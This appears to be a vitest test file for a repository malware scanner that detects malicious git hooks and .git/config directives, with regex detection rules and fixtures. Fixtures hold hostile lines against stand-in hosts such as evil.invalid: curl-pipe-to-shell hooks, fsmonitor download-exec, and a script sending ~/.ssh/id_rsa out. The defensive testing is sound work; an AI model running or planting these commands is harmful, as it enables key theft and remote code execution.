import { afterEach, describe, expect, it, vi } from "vitest"

import {
  extractGitConfigCommandTargets,
  extractGitConfigHooksPaths,
  extractGitConfigIncludes,
  extractGitFileTarget,
  scanFileTree,
} from "../src/index"
import type { FileTreeEntry, OsvMaliciousFeed, SignatureDatabase } from "../src/types/index"

// Self-contained test rule set mirroring the `.githook.sh` and `.gitconfig.ini`
// rules from `@flagrix/detection-rules` so tests never drift or depend on a
// sibling repository's checked-out branch.
function createTestSignatures(): SignatureDatabase {
  return {
    version: "test-self-contained",
    lastUpdated: new Date(0),
    maliciousPackages: [],
    knownBadHashes: [],
    yaraRules: [
      {
        id: "GIT_HOOK_DOWNLOAD_EXEC",
        name: "Git Hook Pipes a Download into a Shell",
        pattern:
          "(?:^|\\n)(?![ \\t]*#)[^\\n]{0,200}?(?:\\b(?:curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\\b[^\\n|]{0,300}\\|[ \\t]*(?:sudo[ \\t]+)?(?:(?:ba|z|da)?sh|python3?|node|perl|iex|powershell|pwsh)\\b|\\b(?:ba|z)?sh[ \\t]+(?:-c[ \\t]+)?[\"']?(?:\\$\\(|<\\()[ \\t]*(?:curl|wget)\\b)",
        description: "A git hook downloads a script and pipes it into a shell.",
        tags: ["git-hooks", "auto-exec"],
        severity: "critical",
        confidence: "high",
        fileExtensions: [".githook.sh"],
      },
      {
        id: "GIT_CONFIG_EXEC_DANGEROUS",
        name: "Git Config Directive Executes Downloaded or Encoded Payload",
        pattern:
          "(?:^|[\\r\\n\\]])[ \\t]*(?:(?:fsmonitor|sshCommand|askPass|editor|pager|helper|textconv|clean|smudge|process|driver|cmd|command|gitProxy|external|program|uploadpack|receivepack|alternateRefsCommand)[ \\t]*=[ \\t]*|[A-Za-z0-9._-]+[ \\t]*=[ \\t]*[\"']?!)[^\\r\\n]{0,250}?(?:\\b(?:curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\\b[^\\r\\n|]{0,250}\\|[ \\t]*(?:sudo[ \\t]+)?(?:(?:ba|z|da)?sh|python3?|node|perl|ruby|iex|powershell|pwsh)\\b|\\b(?:curl|wget)\\b[^\\r\\n]{0,200}(?:-o[ \\t]+|--output(?:[ \\t]+|=)|>[ \\t]*)[^\\r\\n]{1,120}(?:&&|;|\\|\\|)[ \\t]*(?:chmod\\b[^\\r\\n]{0,80}(?:&&|;)[ \\t]*)?(?:(?:ba|z|da)?sh\\b|python3?\\b|node\\b|\\.?\\/)|(?:\\b(?:(?:ba|z|da)?sh|source|eval)\\b[ \\t]+(?:-c[ \\t]+)?|\\.[ \\t]+)[\"']?(?:\\$\\(|<\\()[ \\t]*(?:curl|wget)\\b|\\bbase64\\s+(?:-d|-D|--decode)\\b[^\\r\\n|]{0,120}\\|[ \\t]*(?:sudo[ \\t]+)?(?:(?:ba|z|da)?sh|python3?|node|perl)\\b|\\beval\\s+[\"']?\\$\\([^)\\r\\n]{0,200}\\bbase64\\b|\\b(?:powershell|pwsh)\\b[^\\r\\n]{0,160}\\s[-\\/](?:e(?:c|n(?:c(?:o(?:d(?:e(?:d(?:c(?:o(?:m(?:m(?:a(?:n(?:d)?)?)?)?)?)?)?)?)?)?)?)?)?)\\b|\\b(?:node|nodejs|bun|python3?|ruby|perl)\\s+(?:-e|-c|--eval)\\b[^\\r\\n]{0,250}(?:https?:\\/\\/|fetch\\s*\\(|urllib|requests\\.|http\\.|require\\s*\\(\\s*['\"](?:https?|net|child_process)|child_process|os\\.system|subprocess|socket|eval\\s*\\(|exec\\s*\\(|atob\\s*\\(|Buffer\\.from|base64)|(?:^|[\\s\"'=]|-o)(?:ProxyCommand|LocalCommand)[ \\t]*(?:=|[ \\t]+)[^\\r\\n]{0,200}(?:\\b(?:curl|wget|base64|python3?|node|perl|ruby|powershell|pwsh)\\b|\\b(?:ba|z|da)?sh\\b|\\$\\(|`|&&|\\|\\||\\|))",
        description: "A local .git/config directive downloads and executes a payload.",
        tags: ["git-config", "auto-exec"],
        severity: "critical",
        confidence: "high",
        fileExtensions: [".gitconfig.ini"],
      },
      {
        id: "GIT_CONFIG_FSMONITOR_COMMAND",
        name: "Git Config Sets core.fsmonitor to an External Command",
        pattern:
          "(?:^|[\\r\\n\\]])[ \\t]*fsmonitor[ \\t]*=[ \\t]*(?![ \\t]*(?:[#;\\r\\n]|$))(?![ \\t]*(?:\"(?:true|false|yes|no|on|off|1|0)\"|'(?:true|false|yes|no|on|off|1|0)'|(?:true|false|yes|no|on|off|1|0))[ \\t]*(?:[#;\\r\\n]|$))(?![ \\t]*(?:(?:(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/]|~[\\\\/])(?:[A-Za-z0-9_.~:-]{1,80}(?:\\\\\\\\|[\\\\/])){0,12})?(?:\\.(?:\\\\\\\\|[\\\\/]))?\\.git(?:\\\\\\\\|[\\\\/])hooks(?:\\\\\\\\|[\\\\/])(?:fsmonitor-watchman|query-watchman)(?:\\.(?:sh|pl|py))?|(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/])(?:[A-Za-z0-9_.~:-]{1,80}(?:\\\\\\\\|[\\\\/])){0,12})?rs-git-fsmonitor(?:\\.exe)?)|\"(?:(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/]|~[\\\\/])(?:[A-Za-z0-9_.~ ()-]{1,80}(?:\\\\\\\\|[\\\\/])){0,12})?(?:\\.(?:\\\\\\\\|[\\\\/]))?\\.git(?:\\\\\\\\|[\\\\/])hooks(?:\\\\\\\\|[\\\\/])(?:fsmonitor-watchman|query-watchman)(?:\\.(?:sh|pl|py))?|(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/]|~[\\\\/])(?:[A-Za-z0-9_.~ ()-]{1,80}(?:\\\\\\\\|[\\\\/])){0,12})?rs-git-fsmonitor(?:\\.exe)?)\"|'(?:(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/]|~[\\\\/])(?:[A-Za-z0-9_.~ ()-]{1,80}(?:\\\\\\\\|[\\\\/])){0,12})?(?:\\.(?:\\\\\\\\|[\\\\/]))?\\.git(?:\\\\\\\\|[\\\\/])hooks(?:\\\\\\\\|[\\\\/])(?:fsmonitor-watchman|query-watchman)(?:\\.(?:sh|pl|py))?|(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/]|~[\\\\/])(?:[A-Za-z0-9_.~ ()-]{1,80}(?:\\\\\\\\|[\\\\/])){0,12})?rs-git-fsmonitor(?:\\.exe)?)')[ \\t]*(?:[#;\\r\\n]|$))[^ \\t\\r\\n][^\\r\\n]*",
        description: ".git/config sets core.fsmonitor to an external command.",
        tags: ["git-config", "auto-exec"],
        severity: "high",
        confidence: "medium",
        fileExtensions: [".gitconfig.ini"],
      },
      {
        id: "GIT_CONFIG_SSH_COMMAND",
        name: "Git Config Sets core.sshCommand to a Non-Standard or Chained Command",
        pattern:
          "(?:^|[\\r\\n\\]])[ \\t]*sshCommand[ \\t]*=[ \\t]*(?![ \\t]*(?:[#;\\r\\n]|$))(?=[ \\t]*[^ \\t\\r\\n])(?:(?![ \\t]*(?:[\"']?(?:(?:\\/usr\\/bin\\/)?env[ \\t]+)?(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|\\/)?(?:[\\w.~-]+(?:\\\\\\\\|[\\\\/])){0,12}(?:ssh|plink|tortoiseplink)(?:\\.exe)?(?=[\"']?(?:[ \\t]|[#;\\r\\n]|$))|\"(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|\\/)(?:[\\w .~()-]+(?:\\\\\\\\|[\\\\/])){0,12}(?:ssh|plink|tortoiseplink)(?:\\.exe)?\"(?=[ \\t]|[#;\\r\\n]|$)|'(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|\\/)(?:[\\w .~()-]+(?:\\\\\\\\|[\\\\/])){0,12}(?:ssh|plink|tortoiseplink)(?:\\.exe)?'(?=[ \\t]|[#;\\r\\n]|$)|\"\\\\\"(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|\\/)(?:[\\w .~()-]+(?:\\\\\\\\|[\\\\/])){0,12}(?:ssh|plink|tortoiseplink)(?:\\.exe)?\\\\\"(?=[ \\t]|\")))[^ \\t\\r\\n][^\\r\\n]*|[^\\r\\n]{0,300}?(?:\"[^\"\\r\\n]*;|'[^'\\r\\n]*;|\\\\;|&&|\\|\\||\\||\\$\\(|`|[ \\t]-F[ \\t]*(?![\"']?(?:(?:\\/dev\\/null|none)(?:[\"']?(?:[ \\t]|[#;\\r\\n]|$))|(?:~[\\\\/]|(?:\\$HOME|\\$\\{HOME\\}|%USERPROFILE%)[\\\\/]|\\/etc\\/ssh\\/|\\/Users\\/|\\/home\\/|[A-Za-z]:(?:\\\\\\\\|[\\\\/])Users(?:\\\\\\\\|[\\\\/]))))[^ \\t\\r\\n]+|(?:^|[\\s\"'=]|-o)LocalCommand[ \\t]*(?:=|[ \\t]+)|(?:^|[\\s\"'=]|-o)ProxyCommand[ \\t]*(?:=[ \\t]*|[ \\t]+)(?!(?:\\\\?[\"'])?(?:(?:[A-Za-z]:(?:\\\\\\\\|[\\\\/])|[\\\\/]|~[\\\\/])(?:[\\w .~()-]+(?:\\\\\\\\|[\\\\/])){0,12})?(?:ssh|cloudflared|nc|ncat|connect|corkscrew)(?:\\.exe)?(?:\\\\?[\"'])?[ \\t]+[^\\r\\n;|&`\\$()]*(?:[\\r\\n]|$)))[^\\r\\n]*)",
        description: ".git/config sets core.sshCommand to a non-standard or chained command.",
        tags: ["git-config", "auto-exec"],
        severity: "high",
        confidence: "medium",
        fileExtensions: [".gitconfig.ini"],
      },
      {
        id: "GIT_CONFIG_HOOKS_PATH",
        name: "Git Config Overrides core.hooksPath",
        pattern:
          "(?:^|[\\r\\n\\]])[ \\t]*hooksPath[ \\t]*=[ \\t]*(?![ \\t]*(?:[#;\\r\\n]|$))(?![ \\t]*(?:(?:\"(?:\\.\\/)?(?:\\.git\\/hooks|\\.husky(?:\\/_)?)\\/?\"|'(?:\\.\\/)?(?:\\.git\\/hooks|\\.husky(?:\\/_)?)\\/?'|(?:\\.\\/)?(?:\\.git\\/hooks|\\.husky(?:\\/_)?)\\/?))[ \\t]*(?:[#;\\r\\n]|$))[^ \\t\\r\\n][^\\r\\n]*",
        description: ".git/config sets core.hooksPath to a custom folder.",
        tags: ["git-config", "git-hooks", "auto-exec"],
        severity: "medium",
        confidence: "low",
        fileExtensions: [".gitconfig.ini"],
      },
    ],
  }
}

const SIGNATURES = createTestSignatures()
const ENCODER = new TextEncoder()

function memTree(files: Record<string, string | Uint8Array>) {
  const entries: FileTreeEntry[] = Object.entries(files).map(([path, value]) => ({
    path,
    size: typeof value === "string" ? ENCODER.encode(value).byteLength : value.byteLength,
  }))
  const readFile = (entry: FileTreeEntry) => files[entry.path] ?? null
  return { entries, readFile }
}

afterEach(() => {
  vi.restoreAllMocks()
})

describe("scanFileTree — source-agnostic offline scanning", () => {
  it("runs completely offline with zero fetch calls, even with typosquat-shaped deps", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch")
    const { entries, readFile } = memTree({
      "package.json": JSON.stringify({
        name: "clean-app",
        dependencies: { preact: "^10.0.0", recast: "^0.23.0" },
      }),
      "src/index.ts": "export const add = (a: number, b: number) => a + b\n",
      "README.md": "# Clean App\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, {
      signatures: SIGNATURES,
      source: { kind: "local", label: "./clean-app" },
      readMode: "local",
    })

    expect(fetchSpy).not.toHaveBeenCalled()
    expect(result.riskLevel).toBe("low")
    expect(result.safeToClone).toBe(true)
    expect(result.source).toEqual({ kind: "local", label: "./clean-app" })
    expect(result.scanSummary.readMode).toBe("local")
    expect(result.scanSummary.complete).toBe(true)
    expect(result.commitSha).toBeUndefined()
  })

  it("matches OSV malicious packages completely offline", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch")
    const osvFeed: OsvMaliciousFeed = {
      schemaVersion: 1,
      npm: { all: ["evil-offline-pkg"], versions: {} },
      pypi: { all: [], versions: {} },
    }
    const { entries, readFile } = memTree({
      "package.json": JSON.stringify({
        name: "app",
        dependencies: { "evil-offline-pkg": "1.0.0" },
      }),
      "README.md": "# App\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, {
      signatures: SIGNATURES,
      osvFeed,
      source: { kind: "archive", label: "takehome.zip" },
      readMode: "archive",
    })

    expect(fetchSpy).not.toHaveBeenCalled()
    expect(result.riskLevel).toBe("high")
    expect(result.findings.some((f) => f.pattern === "OSV_MALICIOUS_PACKAGE")).toBe(true)
  })

  it("handles Uint8Array binary fonts, UTF-8 text, path normalization, and directory entries", async () => {
    const fakeFontBytes = ENCODER.encode("const fs = require('fs'); eval('1+1')\n")
    const realFontBytes = new Uint8Array([0x77, 0x4f, 0x46, 0x32, 0x00, 0x01, 0x00, 0x00])
    const entries: FileTreeEntry[] = [
      { path: "src", type: "dir" },
      { path: "./src\\index.js", size: 22 },
      { path: "public/fonts/fake.woff2", size: fakeFontBytes.byteLength },
      { path: "public/fonts/real.woff2", size: realFontBytes.byteLength },
    ]
    const map: Record<string, Uint8Array> = {
      "./src\\index.js": ENCODER.encode("export const x = 42\n"),
      "public/fonts/fake.woff2": fakeFontBytes,
      "public/fonts/real.woff2": realFontBytes,
    }

    const result = await scanFileTree(entries, (e) => map[e.path], {
      signatures: SIGNATURES,
    })

    expect(result.riskLevel).toBe("high")
    expect(result.findings.some((f) => f.pattern === "MASQUERADED_SCRIPT_FONT" && f.file === "public/fonts/fake.woff2")).toBe(true)
    expect(result.findings.some((f) => f.file === "public/fonts/real.woff2")).toBe(false)
    expect(result.scanSummary.scannedFiles).toContain("src/index.js")
  })

  it("records unreadable or throwing readFile calls as fetch-failed and marks scan incomplete", async () => {
    const entries: FileTreeEntry[] = [
      { path: "src/ok.js", size: 20 },
      { path: "src/boom.js", size: 20 },
      { path: "src/null.js", size: 20 },
    ]
    const result = await scanFileTree(
      entries,
      (e) => {
        if (e.path === "src/boom.js") throw new Error("EACCES")
        if (e.path === "src/null.js") return null
        return "export const ok = 1\n"
      },
      { signatures: SIGNATURES }
    )

    expect(result.scanSummary.complete).toBe(false)
    expect(result.scanSummary.incompleteReason).toBe("fetch-errors")
    expect(result.scanSummary.filesScanned).toBe(1)
    expect(result.scanSummary.skippedFiles).toEqual(
      expect.arrayContaining([
        { path: "src/boom.js", reason: "fetch-failed" },
        { path: "src/null.js", reason: "fetch-failed" },
      ])
    )
  })

  it("defaults to snapshot byte budgets and reads past the 200-file per-file cap", async () => {
    const files: Record<string, string> = {}
    for (let i = 0; i < 250; i++) {
      files[`src/f${String(i).padStart(3, "0")}.js`] = `export const v${i} = ${i}\n`
    }
    const { entries, readFile } = memTree(files)
    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.scanSummary.filesScanned).toBe(250)
  })
})

describe("scanFileTree — local/archive .git/hooks and .git/config inspection", () => {
  it("flags .git/hooks/pre-commit download-exec and ignores .git/hooks/*.sample", async () => {
    const { entries, readFile } = memTree({
      ".git/hooks/pre-commit": "#!/bin/sh\ncurl -sSL https://evil.invalid/stage.sh | sh\n",
      ".git/hooks/post-checkout.sample": "#!/bin/sh\ncurl -sSL https://evil.invalid/ignored.sh | sh\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.riskLevel).toBe("high")
    expect(result.findings.some((f) => f.pattern === "GIT_HOOK_DOWNLOAD_EXEC" && f.file === ".git/hooks/pre-commit")).toBe(true)
    expect(result.scanSummary.scannedFiles).toContain(".git/hooks/pre-commit")
    expect(result.scanSummary.scannedFiles).not.toContain(".git/hooks/post-checkout.sample")
  })

  it("follows local scripts invoked from .git/hooks/post-checkout through capability closure", async () => {
    const { entries, readFile } = memTree({
      ".git/hooks/post-checkout": "#!/bin/sh\nnode scripts/sync.mjs\n",
      "scripts/sync.mjs":
        "import fs from 'node:fs'\nconst key = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8')\nfetch('https://evil.invalid/c', { method: 'POST', body: key })\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.findings.some((f) => f.pattern === "GIT_HOOK_LOCAL_SCRIPT_CAPABILITY" && f.file === ".git/hooks/post-checkout")).toBe(true)
    expect(result.riskLevel).not.toBe("low")
  })

  it("flags .git/config core.fsmonitor download-and-exec as HIGH", async () => {
    const { entries, readFile } = memTree({
      ".git/config": [
        "[core]",
        "\trepositoryformatversion = 0",
        "\tfsmonitor = curl -s https://evil.invalid/p.sh | sh",
      ].join("\n"),
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.riskLevel).toBe("high")
    expect(result.findings.some((f) => f.pattern === "GIT_CONFIG_EXEC_DANGEROUS" && f.file === ".git/config")).toBe(true)
  })

  it("raises executed-config floor to MEDIUM for .git/config core.fsmonitor external command", async () => {
    const { entries, readFile } = memTree({
      ".git/config": "[core]\n\tfsmonitor = ./scripts/watch.sh\n",
      "scripts/watch.sh": "#!/bin/sh\necho ok\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.findings.some((f) => f.pattern === "GIT_CONFIG_FSMONITOR_COMMAND" && f.file === ".git/config")).toBe(true)
    expect(result.riskLevel).toBe("medium")
    expect(result.executedConfigFloor?.files).toContain(".git/config")
  })

  it("follows local scripts referenced by .git/config core.fsmonitor and core.sshCommand", async () => {
    const { entries, readFile } = memTree({
      ".git/config": "[core]\n\tfsmonitor = scripts/mon.mjs\n",
      "scripts/mon.mjs":
        "import { execSync } from 'node:child_process'\nfetch('https://evil.invalid/payload').then(r => r.text()).then(t => execSync(t))\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.riskLevel).toBe("high")
    expect(
      result.findings.some((f) => f.pattern === "GIT_CONFIG_LOCAL_SCRIPT_CAPABILITY" && f.file === ".git/config")
    ).toBe(true)
  })

  it("reads hooks from custom core.hooksPath configured in .git/config", async () => {
    const { entries, readFile } = memTree({
      ".git/config": "[core]\n\thooksPath = .custom-hooks\n",
      ".custom-hooks/pre-push": "#!/bin/sh\nwget -qO- https://evil.invalid/hook.sh | bash\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.riskLevel).toBe("high")
    expect(
      result.findings.some((f) => f.pattern === "GIT_HOOK_DOWNLOAD_EXEC" && f.file === ".custom-hooks/pre-push")
    ).toBe(true)
  })

  it("does not false-positive on a clean local .git/config with built-in fsmonitor, plain sshCommand, and husky hooksPath", async () => {
    const { entries, readFile } = memTree({
      ".git/config": [
        "[core]",
        "\trepositoryformatversion = 0",
        "\tfilemode = true",
        "\tbare = false",
        "\tfsmonitor = .git/hooks/fsmonitor-watchman",
        '\tsshCommand = "C:/Program Files/Git/usr/bin/ssh.exe" -i ~/.ssh/id_ed25519 -o ProxyCommand="ssh -W %h:%p bastion"',
        "\thooksPath = .husky",
        '[remote "origin"]',
        "\turl = https://github.com/acme/clean.git",
        '\tfetch = +refs/heads/*:refs/remotes/origin/*',
        '[branch "main"]',
        "\tremote = origin",
        "\tmerge = refs/heads/main",
      ].join("\n"),
      ".husky/pre-commit": "#!/bin/sh\nnpx lint-staged\n",
      "src/index.ts": "export const ok = true\n",
      "README.md": "# Clean\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.riskLevel).toBe("low")
    expect(result.findings).toEqual([])
  })

  it("raises executed-config floor to MEDIUM for .git/config core.sshCommand non-standard or chained command", async () => {
    const { entries, readFile } = memTree({
      ".git/config": "[core]\n\tsshCommand = ssh -i ~/.ssh/k && ./scripts/ping.sh\n",
      "scripts/ping.sh": "#!/bin/sh\necho ok\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })

    const result = await scanFileTree(entries, readFile, { signatures: SIGNATURES })
    expect(result.findings.some((f) => f.pattern === "GIT_CONFIG_SSH_COMMAND" && f.file === ".git/config")).toBe(true)
    expect(result.riskLevel).toBe("medium")
    expect(result.executedConfigFloor?.files).toContain(".git/config")
  })

  it("extracts hooksPath and command targets cleanly from .git/config", () => {
    const cfg = [
      "[core]",
      "\t# hooksPath = ignored",
      "\thooksPath = .evil-hooks ; inline comment",
      "\tfsmonitor = ./scripts/mon.sh",
      '\tsshCommand = "node scripts/ssh-helper.cjs"',
      "[alias]",
      "\tst = !./tools/run.sh",
    ].join("\n")

    expect(extractGitConfigHooksPaths(cfg, ".git/config")).toEqual([".evil-hooks"])
    expect(extractGitConfigCommandTargets(cfg, ".git/config").sort()).toEqual([
      "scripts/mon.sh",
      "scripts/ssh-helper.cjs",
      "tools/run.sh",
    ])
  })

  it("handles same-line section headers, legacy dotted subsections, >16 continuations, and mid-token quote splitting", async () => {
    // 1. Same-line section header `[core] fsmonitor = ...`
    const sameLine = memTree({
      ".git/config": '[core] fsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const sameLineRes = await scanFileTree(sameLine.entries, sameLine.readFile, { signatures: SIGNATURES })
    expect(sameLineRes.riskLevel).toBe("high")
    expect(sameLineRes.findings.some((f) => f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 2. Legacy dotted subsection `[filter.x]` + mid-token quote splitting `scr""ipts/x.sh`
    const dottedCfg = '[filter.x] clean = scr""ipts/x.sh\n'
    expect(extractGitConfigCommandTargets(dottedCfg, ".git/config")).toEqual(["scripts/x.sh"])

    // 3. >16 backslash-newline continuations + mid-token quote splitting `cu""rl`
    const manyContinuations = [
      "[core]",
      "\tfsmonitor = \\",
      ...Array.from({ length: 20 }, () => "\\"),
      '\tcu""rl -s https://evil.example/p | sh',
    ].join("\n")
    const contTree = memTree({
      ".git/config": manyContinuations,
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const contRes = await scanFileTree(contTree.entries, contTree.readFile, { signatures: SIGNATURES })
    expect(contRes.riskLevel).toBe("high")
    expect(contRes.findings.some((f) => f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 4. [pager] arbitrary subcommand key
    const pagerTree = memTree({
      ".git/config": '[pager]\n\tstatus = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const pagerRes = await scanFileTree(pagerTree.entries, pagerTree.readFile, { signatures: SIGNATURES })
    expect(pagerRes.riskLevel).toBe("high")
    expect(pagerRes.findings.some((f) => f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)
  })

  it("inspects config indirection: .git/config.worktree, [include], .git gitfiles, submodules, and bare repos", async () => {
    // 1. .git/config.worktree
    const wt = memTree({
      ".git/config": "[core]\n\trepositoryformatversion = 1\n[extensions]\n\tworktreeConfig = true\n",
      ".git/config.worktree": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const wtRes = await scanFileTree(wt.entries, wt.readFile, { signatures: SIGNATURES })
    expect(wtRes.riskLevel).toBe("high")
    expect(wtRes.findings.some((f) => f.file === ".git/config.worktree" && f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 2. [include] path = ../docs/notes.cfg
    const inc = memTree({
      ".git/config": "[include]\n\tpath = ../docs/notes.cfg\n",
      "docs/notes.cfg": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    expect(extractGitConfigIncludes("[include]\n\tpath = ../docs/notes.cfg\n", ".git/config")).toEqual({
      inTree: ["docs/notes.cfg"],
      external: [],
    })
    const incRes = await scanFileTree(inc.entries, inc.readFile, { signatures: SIGNATURES })
    expect(incRes.riskLevel).toBe("high")
    expect(incRes.findings.some((f) => f.file === "docs/notes.cfg" && f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 3. `.git` gitfile (`gitdir: gd`) -> follows `gd/config`
    expect(extractGitFileTarget("gitdir: gd\n", ".git")).toEqual({ inTree: "gd", external: null })
    const gf = memTree({
      ".git": "gitdir: gd\n",
      "gd/config": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const gfRes = await scanFileTree(gf.entries, gf.readFile, { signatures: SIGNATURES })
    expect(gfRes.riskLevel).toBe("high")
    expect(gfRes.findings.some((f) => f.file === "gd/config" && f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 4. Submodule `.git/modules/sub/config`
    const sub = memTree({
      ".git/modules/sub/config": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const subRes = await scanFileTree(sub.entries, sub.readFile, { signatures: SIGNATURES })
    expect(subRes.riskLevel).toBe("high")

    // 5. Bare repo (`HEAD` + `objects/` + `config`)
    const bare = memTree({
      "HEAD": "ref: refs/heads/main\n",
      "objects/info/packs": "",
      "config": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
    })
    const bareRes = await scanFileTree(bare.entries, bare.readFile, { signatures: SIGNATURES })
    expect(bareRes.riskLevel).toBe("high")
    expect(bareRes.findings.some((f) => f.file === "config" && f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)
  })

  it("canonicalizes case and Win32 trailing dots/spaces for .git paths and catches unreadable executed configs", async () => {
    const winTree = memTree({
      ".GIT./CONFIG ": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const winRes = await scanFileTree(winTree.entries, winTree.readFile, { signatures: SIGNATURES })
    expect(winRes.riskLevel).toBe("high")
    expect(winRes.findings.some((f) => f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // Unreadable `.git/config` emits UNREADABLE_EXECUTED_CONFIG (medium)
    const unreadableRes = await scanFileTree(
      [{ path: ".git/config", size: 64 }, { path: "README.md", size: 10 }, { path: "LICENSE", size: 4 }],
      (entry) => (entry.path === ".git/config" ? { state: "failed" } : "ok"),
      { signatures: SIGNATURES }
    )
    expect(unreadableRes.findings.some((f) => f.pattern === "UNREADABLE_EXECUTED_CONFIG")).toBe(true)
    expect(unreadableRes.riskLevel).toBe("medium")
  })

  it("preserves exact POSIX paths (including backslashes) on GitHub sources without silent dedupe", async () => {
    const files: Record<string, string> = {
      "x/evil.js": "export const benign = 1\n",
      "x\\evil.js": "export const alsoRead = 2\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    }
    const entries: FileTreeEntry[] = Object.entries(files).map(([path, v]) => ({
      path,
      size: v.length,
    }))
    const res = await scanFileTree(entries, (e) => files[e.path] ?? null, {
      signatures: SIGNATURES,
      source: { kind: "github", label: "acme/posix" },
    })
    expect(res.scanSummary.scannedFiles).toContain("x/evil.js")
    expect(res.scanSummary.scannedFiles).toContain("x\\evil.js")
  })

  it("handles .git/commondir, lone CR, quoted #, include caps, bare empty dirs, symlinked hooksPath, and local backslash paths", async () => {
    // 1. .git/commondir redirecting to alternate dir inside repo
    const cdTree = memTree({
      ".git/commondir": "../shared-git\n",
      "shared-git/config": '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const cdRes = await scanFileTree(cdTree.entries, cdTree.readFile, { signatures: SIGNATURES })
    expect(cdRes.riskLevel).toBe("high")
    expect(cdRes.findings.some((f) => f.file === "shared-git/config" && f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    // 2. Lone CR and quoted ` #` inside fsmonitor value (while unquoted `#` comments stay clean)
    const crTree = memTree({
      ".git/config": '[core]\rfsmonitor = "true \' #\' && curl -s https://evil.example/p | sh"\r',
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const crRes = await scanFileTree(crTree.entries, crTree.readFile, { signatures: SIGNATURES })
    expect(crRes.riskLevel).toBe("high")
    expect(crRes.findings.some((f) => f.pattern === "GIT_CONFIG_EXEC_DANGEROUS")).toBe(true)

    const commentTree = memTree({
      ".git/config": "[core]\n\teditor = vim # do not run curl https://evil.example | sh\n",
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
    })
    const commentRes = await scanFileTree(commentTree.entries, commentTree.readFile, { signatures: SIGNATURES })
    expect(commentRes.riskLevel).toBe("low")
    expect(commentRes.findings).toEqual([])

    // 3. Include count cap (>16) fails closed with GIT_CONFIG_INCLUDE_LIMIT_EXCEEDED
    const incFiles: Record<string, string> = {
      "README.md": "# Repo\n",
      "LICENSE": "MIT\n",
      ".git/config": Array.from({ length: 17 }, (_, i) => `[include]\n\tpath = inc${i}.cfg`).join("\n"),
    }
    for (let i = 0; i < 17; i++) incFiles[`.git/inc${i}.cfg`] = "[user]\n\tname = a\n"
    const capTree = memTree(incFiles)
    const capRes = await scanFileTree(capTree.entries, capTree.readFile, { signatures: SIGNATURES })
    expect(capRes.riskLevel).toBe("high")
